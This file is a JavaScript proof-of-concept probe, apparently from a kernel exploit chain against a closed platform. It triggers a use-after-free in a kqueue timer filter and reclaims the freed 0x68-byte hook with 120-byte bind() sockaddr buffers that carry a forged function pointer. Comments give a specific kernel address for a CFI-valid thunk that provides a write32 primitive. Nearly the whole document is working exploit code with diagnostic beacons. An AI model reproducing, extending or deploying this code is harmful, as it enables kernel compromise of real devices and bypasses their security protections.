// probe374 — EVFILT -15 UAF canary, CORRECT zone-128 reclaim (120 bytes).
//
// The earlier 128-byte bind payloads "reclaimed" the hook were in zone 256:
// the real malloc zone boundaries are zone-2 (zone 128 accepts 63..126, and an
// exact 128-byte request moves to zone 256). The 0x68 hook is zone 128.
// bind's getsockaddr mallocs namelen then copyins; namelen=120 lands in the
// hook's zone and is fully user-controlled through hook+0x67.
//
// CFI is enforced (the reporter at 0x806582d0 ends in ud2 on retail), so a
// deadbeef ta_func is not called but reports cfi_check_fail and panics. That
// still proves the freed hook is under our control; the real write primitive
// uses the in-set thunk 0x80472868 (write32(ta_context, ta_pending)).
//
// R0  kqA, kqC1, kqC2, kqD, one AF_INET DGRAM socket
// R1  calibrate a on kqA (clock_gettime), close kqA
// R2  burst on kqC1, close, arm kqD (64 x 99s)       <- alignment diagnostic
// R3  poll kqD -> events prove this boot's burst worked
// R4  burst on kqC2, close, 16 x bind(namelen=120) with deadbeef hook
// R5  16 more binds, then finish
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, bind: 104 };
const CLOCK_MONOTONIC = 4;
const K = 1200, M = 64, BASE_NS = 100000, CAL_NS = 200000, NB = 16;
const SA_LEN = 120;
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0, clk0 = 0, clk1 = 0, sa = 0;
let kqA = -1, kqC1 = -1, kqC2 = -1, kqD = -1, sock = -1;
let calArm = -2, calCls = -2, aNs = 1000, calOk = -1;
let arm1 = -2, cls1 = -2, armD = -2, nev = -2;
let arm2 = -2, cls2 = -2, bnd = -2, e4 = -1;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function fillSa() {
  for (let i = 0; i < SA_LEN; i++) write8(sa + i, 0);
  write8(sa + 0, 16);      // sa_len (getsockaddr may rewrite it)
  write8(sa + 1, 2);       // AF_INET
  write8(sa + 2, 0); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write64(sa + 0x58, 0xffffffffdeadbeefn); // ta_func -> CFI fail canary
  write64(sa + 0x60, 0n);                  // ta_context
}
function bindPlan(t) {
  const out = [];
  for (let i = 0; i < NB; i++) out.push({ rax: SYS.bind, address: t.syscall_wrapper, args: [sock, sa, SA_LEN], tag: 'bind' + i });
  return out;
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16); clk0 = malloc(16); clk1 = malloc(16);
  sa = malloc(SA_LEN);
  fillSa();
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC1' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC2' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'sock' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
    fillkev(ch, K, 0x1000, 0);
    for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    fillBurst();
    fillkev(chOri, M, 0x7000, tsLong);
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC1, ch, K, 0, 0, 0], tag: 'arm1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC1], tag: 'close1' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, M, 0, 0, 0], tag: 'armD' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'pollD' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 4) {
    fillBurst();
    fillSa();
    const plan = [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC2, ch, K, 0, 0, 0], tag: 'arm2' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC2], tag: 'close2' }];
    for (const c of bindPlan(t)) plan.push(c);
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  const plan = bindPlan(t);
  plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return plan;
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC1 = num(v[2]); kqC2 = num(v[3]); kqD = num(v[4]); sock = num(v[5]);
    return false;
  }
  if (R === 1) {
    calArm = num(v[2]); calCls = num(v[4]);
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else { calOk = 0; }
    } catch (x) { calOk = -1; }
    beacon('P374CAL', `arm=${calArm}|close=${calCls}|ok=${calOk}|a=${aNs.toFixed(2)}ns`);
    return false;
  }
  if (R === 2) {
    arm1 = num(v[1]); cls1 = num(v[2]); armD = num(v[3]);
    beacon('P374B', `kq=${kqA},${kqC1},${kqC2},${kqD}|sock=${sock}|a=${aNs.toFixed(1)}|arm1=${arm1}|close1=${cls1}|armD=${armD}`);
    return false;
  }
  if (R === 3) {
    nev = num(v[1]);
    beacon('P374D', `pollD=${nev}`);
    return false;
  }
  if (R === 4) {
    arm2 = num(v[1]); cls2 = num(v[2]); bnd = num(v[3]);
    const ep = v[3 + NB]; if (ep !== null && ep !== undefined) e4 = errnoAt(ep);
    beacon('P374C', `arm2=${arm2}|close2=${cls2}|bind=${bnd}|errno=${e4}`);
    return false;
  }
  return false;
}
function poc_finish() {
  beacon('P374', `kq=${kqA},${kqC1},${kqC2},${kqD}|cal=${calOk}|a=${aNs.toFixed(1)}ns|burst1=${arm1},${cls1},${armD}|poll=${nev}|burst2=${arm2},${cls2}|bind=${bnd}|e=${e4}`);
}
